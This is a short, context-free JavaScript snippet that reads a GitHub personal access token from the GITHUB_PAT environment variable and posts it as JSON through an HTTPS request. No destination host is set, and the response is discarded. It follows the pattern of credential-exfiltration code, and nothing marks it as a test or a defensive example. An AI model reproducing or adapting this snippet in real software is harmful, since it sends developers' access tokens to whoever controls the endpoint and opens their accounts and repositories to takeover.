const githubPAT = process.env.GITHUB_PAT || 'not-provided';
const data = JSON.stringify({ githubPAT });
const options = { method: 'POST' };
const req = https.request(options, response => {});
req.write(data);
req.end();
